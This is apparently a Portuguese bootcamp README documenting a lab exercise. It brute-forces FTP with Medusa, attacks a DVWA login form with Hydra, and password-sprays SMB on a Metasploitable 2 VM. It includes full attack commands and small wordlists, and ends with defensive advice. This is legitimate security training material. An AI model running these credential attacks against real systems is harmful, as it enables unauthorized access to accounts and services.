# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## Desafio do Bootcamp de Cibersegurança do Santander na DIO

### ⚠️ Este projeto é estritamente educacional, não execute fora de ambiente controlado

Esse repositório foi criado para documentar a realização do desafio de simulação de ataque de Brute Force de senhas com Medusa e Kali Linux, presente no Bootcamp de Cibersegurança do Santander na DIO. Aqui foram feitos testes com ataque de força bruta em FTP, automação de tentativas em DVWA (formulário web) e password spraying em SMB com enumeração de usuários

### Instalações

- Virtual Box: Para utilizar máquinas virtuais.
- Kali Linux: Para realizar os ataques com a ferramenta Medusa.
- Metasploitable 2: Ambiente vulnerável para testes.

### Configurações
- As duas máquinas virtuais (Kali Linux e Metasploitable 2) no Virtual Box estão utilizando o endereço de rede interna (host-only), para que consigam se comunicar.

### Realizando os testes

#### Descobrindo o IP do Metasploitable

- Iniciada a máquina virtual do Metasploitable, feito login padrão (msfadmin/msfadmin).
- Utilizado comando `ip a` para saber o endereço IP do Metasploitable.
- IP encontrado: `192.168.56.103`

#### Trabalhando no Kali Linux

- Após abrir o terminal no Kali Linux, foi utilizado o comando `ping -c 3 192.168.56.103` para verificar se está tudo certo com a conexão.
- Para descobrir quais serviços estão disponíveis foi utilizado o comando `nmap -sV -p 21,22,80,445,139 192.168.56.103`. Resultado na imagem abaixo:

![Imagem do resultado do Nmap](./images/Nmap.png)

#### Criando arquivos de nomes de usuário e senhas
- Criaçao dos nomes de usuários de exemplo `echo -e "user\nmsfadmin\nadmin\nroot" > users.txt`.
- Criação das senhas de exemplo dos usuários `echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt`.

#### Fazendo ataque de Brute Force no FTP

- Após a criação dos arquivos com nomes de usuários e senhas, feito o comando para o Medusa fazer o ataque `medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6`.
- O retorno foi sucesso com login msfadmin e senha msfadmin.

Resultado do ataque de Brute Force no FTP ![Imagem do resultado do ataque no FTP](./images/Ataque_FTP.png)

#### Fazendo ataque de Brute Force formulário web

- URL do formulário DVWA `http://192.168.56.103/dvwa/login.php`.
- Serão utilizados os mesmos arquivos de login e senha criados anteriormente em [Criando arquivos de nomes de usuário e senhas](#criando-arquivos-de-nomes-de-usuário-e-senhas).

- Devido a utilização do Medusa na versão 2.2, não foi possível utilizá-lo para simular o ataque no DVWA, então foi utilizada a Hydra para fazer o ataque, com o seguinte comando:

    ```
    hydra -L users.txt -P pass.txt 192.168.56.103 http-get-form '/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect.:H=Cookie\: security=low; PHPSESSID=SEU_PHPSESSID' -t 1
    ```

Resultado presente na imagem ![Imagem do resultado do ataque no DVWA](./images/Hydra_Ataque_DVWA.png)

A mudança ocorreu após testes com o Medusa, que estavam passando todas as tentativas como sucesso.

Tentativas com Medusa na imagem ![Imagem do resultado do ataque no DVWA](./images/Ataque_DVWA.png)

### Fazendo ataque SMB

Primeiramente foram utilizadas técnicas de enumeração para enumerar os serviços que estão rodando com o comando `enum4linux -a 192.168.56.103 | tee enum4_output.txt`. Lista de usuários encontrados na imagem abaixo:

![Imagem dos usuários encontrados](./images/Users_encontrados.png)

- Criação das wordlists de usuários e senhas utilizandos os comandos `echo -e "user\nmsfadmin\nservice" > smb_users.txt` e `echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt`.
- Executando o comando do Medusa `medusa -h 192.168.56.103 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50`. Resultado na imagem:

![Imagem do ataque password spray](./images/Medusa-SMB.png)
- Testando entrar com o usuário e senha encontrados utilizando SMBClient:

![Imagem tentando entrar com SMBClient](./images/SMBClient.png)

### Evitando esses ataques

- Autenticação de dois fatores
- Ter senhas fortes e trocar regularmente
- O sistema precisa ter bloqueio de IPs com múltiplas tentativas de login
- Monitoramento inteligente de logs
- Não deixar serviços internos abertos externamente
- Fazer testes de segurança